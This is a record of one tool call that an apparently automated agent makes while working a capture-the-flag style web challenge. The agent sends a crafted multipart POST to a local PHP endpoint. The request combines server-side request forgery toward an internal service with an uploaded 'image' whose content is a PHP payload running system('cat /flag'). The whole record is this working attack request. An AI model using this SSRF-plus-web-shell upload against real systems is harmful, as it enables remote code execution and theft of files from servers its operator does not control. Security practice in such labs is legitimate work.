# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, observe if /sku_process accepts raw multipart with file field and returns processed content or flag","directly_call_identifier":"internal_api_sku_process_file_upload_raw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nContent-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Length: 331\n\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"url\"\n\nhttp://127.0.0.1:4455/sku_process\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"file\"; filename=\"test.jpg\"\nContent-Type: image/jpeg\n\n\u003c?php system('cat /flag'); ?\u003e\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

